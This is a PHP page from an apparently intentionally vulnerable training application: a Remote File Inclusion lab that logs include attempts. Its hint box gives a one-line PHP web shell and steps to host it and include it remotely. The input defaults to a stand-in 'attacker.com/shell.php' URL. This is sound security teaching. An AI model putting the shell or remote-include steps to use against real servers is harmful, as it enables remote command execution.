<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'RFI Lab';
include '../includes/header.php';
?>
<div class="container">
<div class="page-title">🌐 Remote File Inclusion (RFI)</div>
<div class="page-desc">ID: fi-02 | CRITICAL — Requires allow_url_include=On in PHP config</div>
<div class="card">
  <div class="hint-box hint-warn"><div class="hint-title">⚠️ Setup Required</div>
  RFI requires <code>allow_url_include = On</code> in php.ini<br>
  Path: <code>C:\xampp\php\php.ini</code> → Find and set <code>allow_url_include = On</code> → Restart Apache
  </div>
</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">🌐 Remote Include Test</div>
  <form method="GET">
    <div class="form-group"><label>Remote URL</label><input type="text" name="url" value="<?php echo htmlspecialchars($_GET['url']??'http://attacker.com/shell.php'); ?>"></div>
    <button type="submit" class="btn btn-danger">Include Remote File</button>
  </form>
  <div style="margin-top:10px;font-size:12px;color:var(--text2);">
  <?php
  if(isset($_GET['url'])){
    $url=$_GET['url'];
    siem_log($conn,'CRITICAL','RFI_ATTEMPT',"RFI attempt: $url",$url);
    echo '<div class="terminal">Attempted to include: '.htmlspecialchars($url).'<br>For real RFI: setup allow_url_include=On and host a PHP shell</div>';
  }
  ?>
  </div>
</div>
<div class="card">
  <div class="card-title">💡 RFI Attack Setup</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Attack Steps</div>
  1. Create shell.php: <code>&lt;?php system($_GET['cmd']); ?&gt;</code><br>
  2. Host it: <code>python -m http.server 8888</code><br>
  3. Include: <code>?url=http://YOUR_IP:8888/shell.php</code><br>
  4. Execute: <code>?url=http://YOUR_IP:8888/shell.php&cmd=whoami</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
